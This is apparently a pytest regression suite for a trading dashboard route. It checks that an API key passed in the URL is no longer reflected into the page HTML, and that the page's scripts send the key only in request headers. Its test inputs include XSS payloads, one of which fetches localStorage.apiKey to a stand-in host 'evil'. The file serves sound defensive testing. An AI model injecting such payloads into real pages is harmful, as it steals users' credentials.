"""
The service key stays out of the dashboard page and out of every address the page builds (owner 2026-12-23).

/dashboard?key= used to be written into the page's HTML and script, so a crafted link could run script there and read the key the
browser keeps. The page is now the same whatever the address says; static/key_intake.js reads the key in the browser.

The real route body is taken from main.py and run on its own, with main.py's own top-level imports, so a name the route needs but
main.py does not import fails here too.
"""
import ast
import asyncio
import json
import os
import re
import shutil
import subprocess
import types

import pytest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
PLAIN_IMPORTS = {'re', 'html', 'os', 'json', 'hmac', 'typing'}
INTAKE = '<script src="/static/key_intake.js"></script>'
GOOD = 'nk_' + 'aB3_-x' * 7 + 'Z'


@pytest.fixture(scope='module')
def render():
    with open(os.path.join(ROOT, 'main.py'), encoding='utf-8') as f:
        tree = ast.parse(f.read())
    keep = [n for n in tree.body
            if (isinstance(n, ast.Import) and {a.name for a in n.names} <= PLAIN_IMPORTS)
            or (isinstance(n, ast.ImportFrom) and n.module in PLAIN_IMPORTS)]
    route = next(n for n in tree.body if isinstance(n, ast.AsyncFunctionDef) and n.name == 'portfolio_dashboard')
    route.decorator_list = []
    ns = {'Request': object, 'HTMLResponse': lambda content=None, **kw: content}
    exec(compile(ast.Module(body=keep + [route], type_ignores=[]), 'main.py', 'exec'), ns)

    def go(**params):
        out = asyncio.run(ns['portfolio_dashboard'](types.SimpleNamespace(query_params=params)))
        return out if isinstance(out, str) else out.body.decode('utf-8')
    return go


def _node():
    exe = shutil.which('node')
    assert exe, 'node is needed for this test'
    return exe


def _inline_scripts(page):
    return re.findall(r'<script>(.*?)</script>', page, re.S)


@pytest.mark.parametrize('key', [
    GOOD,
    "';fetch('//evil/?k='+localStorage.apiKey);//",
    '"><script>alert(1)</script>',
    '</script><script>alert(1)</script>',
    '\\', 'nk_abc\u2028x', "nk_abc'", 'nk_a b', 'x' * 201,
])
def test_the_page_is_the_same_whatever_key_the_address_holds(render, key):
    assert render(key=key) == render()


def test_the_key_field_and_variable_are_filled_in_the_browser(render):
    page = render(key=GOOD)
    assert "let currentApiKey = window.nrKey ? window.nrKey() : '';" in page
    assert re.search(r'id="api-key-input"[^>]*value=""', page, re.S)


def test_no_key_is_put_in_an_address(render):
    page = render()
    assert '?key=' not in page and '&key=' not in page


def test_the_intake_script_runs_before_any_font_or_style(render):
    page = render()
    assert page.count(INTAKE) == 1
    at = page.index(INTAKE)
    assert page.index('<meta charset') < at < min(page.index('<link'), page.index('<style'))


def test_every_portfolio_request_sends_the_key_in_a_header(render):
    page = render()
    calls = [page[m.start():page.index(';', m.start())] for m in re.finditer(r'\bfetch\(', page)]
    mine = [c for c in calls if c.startswith(('fetch(`/api/portfolio/', "fetch('/api/portfolio/", 'fetch(url', 'fetch(path'))]
    for path in ('balance-summary', 'equity-curve', 'open-positions'):
        assert any(path in c for c in mine), path
    assert [c for c in mine if "'X-API-Key': currentApiKey" not in c] == []


def test_the_inline_scripts_parse(render, tmp_path):
    scripts = _inline_scripts(render())
    assert scripts
    for i, script in enumerate(scripts):
        path = tmp_path / ('inline%d.js' % i)
        path.write_text(script, encoding='utf-8')
        done = subprocess.run([_node(), '--check', str(path)], capture_output=True, text=True)
        assert done.returncode == 0, done.stderr


DOWNLOADS = r'''
const src = require('fs').readFileSync(0, 'utf8');
const out = {fetched: [], clicked: [], alerts: [], revoked: []};
const fields = {'export-month': '03', 'export-month-year': '2026', 'export-year': '2025'};
const document = {
  getElementById: id => ({value: fields[id]}),
  createElement: () => ({click() { out.clicked.push([this.href, this.download]); }, remove() {}}),
  body: {appendChild() {}},
};
let ok = true;
const fetch = async (path, opts) => { out.fetched.push([path, opts.headers]); return {ok, blob: async () => 'B'}; };
const URL = {createObjectURL: b => 'blob:' + b, revokeObjectURL: u => out.revoked.push(u)};
const waits = [];
const setTimeout = (fn, ms) => waits.push([fn, ms]);
const run = new Function('document', 'fetch', 'URL', 'setTimeout', 'alert', 'console', 'window',
  "let currentApiKey = 'nk_k';\n" + src + '\nreturn [downloadMonthlyTrades, downloadYearlyTrades];');
const window = {location: {}};
const [monthly, yearly] = run(document, fetch, URL, setTimeout, m => out.alerts.push(m), {error() {}}, window);
const settle = () => new Promise(r => setImmediate(r));
(async () => {
  await monthly(); await yearly(); await settle();
  ok = false; await monthly(); await settle();
  out.delays = waits.map(w => w[1]); waits.forEach(w => w[0]());
  out.location = window.location.href || null;
  console.log(JSON.stringify(out));
})();
'''


def test_the_csv_buttons_download_with_the_header(render):
    script = next(s for s in _inline_scripts(render()) if 'downloadMonthlyTrades' in s)
    start = re.search(r'(async )?function (downloadCsv|downloadMonthlyTrades)\b', script).start()
    part = script[start:script.index('function showError')]
    done = subprocess.run([_node(), '-e', DOWNLOADS], input=part, capture_output=True, text=True, encoding='utf-8')
    assert done.returncode == 0, done.stderr
    out = json.loads(done.stdout)
    monthly = ['/api/portfolio/trades/monthly-csv?year=2026&month=03', {'X-API-Key': 'nk_k'}]
    yearly = ['/api/portfolio/trades/yearly-csv?year=2025', {'X-API-Key': 'nk_k'}]
    assert out['fetched'] == [monthly, yearly, monthly]
    assert out['clicked'] == [['blob:B', 'trades_2026_03.csv'], ['blob:B', 'trades_2025.csv']]
    assert out['delays'] == [1000, 1000] and out['revoked'] == ['blob:B', 'blob:B']
    assert out['alerts'] == ['Could not download the file. Please try again.']
    assert out['location'] is None


# ---------------------------------------------------------------- the page's own scripts, run
RUN_DASHBOARD = r'''
const c = JSON.parse(require('fs').readFileSync(0, 'utf8'));
const vm = require('vm');
const store = Object.assign({}, c.stored || {});
const guard = () => { if (c.blocked) throw new Error('blocked'); };
const out = {sent: [], asked: 0, left: [], errors: []};
const fake = () => ({value: '', style: {}, innerHTML: '', textContent: '', className: '', dataset: {},
  classList: {add() {}, remove() {}, toggle() {}, contains: () => false}, addEventListener() {}, appendChild() {},
  removeChild() {}, remove() {}, click() {}, setAttribute() {}, scrollIntoView() {}, getContext: () => ({}),
  querySelector: () => fake(), querySelectorAll: () => []});
const made = {};
const el = id => made[id] || (made[id] = fake());
const u = new URL('https://x.test' + c.url);
const ctx = {
  URL, URLSearchParams, console: {log() {}, warn() {}, error() {}},
  document: {getElementById: el, querySelector: () => fake(), querySelectorAll: () => [], addEventListener() {},
    createElement: fake, body: fake(), documentElement: fake()},
  localStorage: {getItem: k => { guard(); return k in store ? store[k] : null; },
    setItem: (k, v) => { guard(); store[k] = String(v); }, removeItem: k => { guard(); delete store[k]; }},
  location: {pathname: u.pathname, search: u.search, hash: u.hash, origin: u.origin,
    replace: to => out.left.push(to), reload() {}},
  history: {replaceState() {}},
  confirm: () => { out.asked += 1; return c.answer !== false; },
  alert() {}, addEventListener() {}, setTimeout() {}, setInterval: () => 1, clearInterval() {},
  fetch: async (url, opts) => {
    out.sent.push([url, ((opts || {}).headers || {})['X-API-Key'] || null]);
    return {ok: true, status: 200, json: async () => ({status: 'not_initialized'})};
  },
};
ctx.window = ctx;
vm.createContext(ctx);
const settle = () => new Promise(r => setImmediate(r));
const run = src => { try { vm.runInContext(src, ctx); } catch (e) { out.errors.push(String(e)); } };
(async () => {
  c.scripts.forEach(run);
  await settle();
  if (c.typed) { el('api-key-input').value = c.typed; run('login()'); await settle(); }
  if (c.logout) { run('logout()'); await settle(); }
  out.field = el('api-key-input').value;
  out.memory = vm.runInContext('currentApiKey', ctx);
  out.stored = store.apiKey === undefined ? null : store.apiKey;
  console.log(JSON.stringify(out));
})();
'''
MINE, THEIRS = 'nk_' + 'v' * 43, 'nk_' + 'a' * 43


@pytest.fixture(scope='module')
def browse(render):
    with open(os.path.join(ROOT, 'static', 'key_intake.js'), encoding='utf-8') as f:
        scripts = [f.read()] + _inline_scripts(render())

    def go(url='/dashboard', **case):
        done = subprocess.run([_node(), '-e', RUN_DASHBOARD], input=json.dumps(dict(case, url=url, scripts=scripts)),
                              capture_output=True, text=True, encoding='utf-8')
        assert done.returncode == 0, done.stderr
        out = json.loads(done.stdout)
        assert out['errors'] == []
        return out
    return go


def _keys(out):
    return {key for _, key in out['sent']}


def test_a_link_to_another_account_does_not_change_the_dashboard_without_a_yes(browse):
    out = browse('/dashboard#key=' + THEIRS, stored={'apiKey': MINE}, answer=False)
    assert (out['asked'], _keys(out), out['stored'], out['field']) == (1, {MINE}, MINE, MINE)
    out = browse('/dashboard#key=' + THEIRS, stored={'apiKey': MINE}, answer=True)
    assert (out['asked'], _keys(out), out['stored'], out['field']) == (1, {THEIRS}, THEIRS, THEIRS)


def test_blocked_storage_still_logs_in_by_link_and_by_form(browse):
    assert _keys(browse('/dashboard#key=' + MINE, blocked=True)) == {MINE}
    out = browse(blocked=True, typed=MINE)
    assert _keys(out) == {MINE} and out['memory'] == MINE


@pytest.mark.parametrize('blocked', [False, True])
def test_logout_leaves_no_key_and_loads_a_fresh_page(browse, blocked):
    out = browse('/dashboard#key=' + MINE, blocked=blocked, logout=True)
    assert (out['stored'], out['memory'], out['field'], out['left']) == (None, '', '', ['/dashboard'])
    after = browse(stored={} if out['stored'] is None else {'apiKey': out['stored']}, blocked=blocked)
    assert (after['sent'], after['memory'], after['field']) == ([], '', '')


def test_the_start_tracking_screen_can_change_the_key(render):
    page = render()
    wizard = page[page.index('<div id="setup-wizard"'):page.index('<div id="dashboard"')]
    assert '<button class="logout-btn" onclick="logout()">Change API Key</button>' in wizard
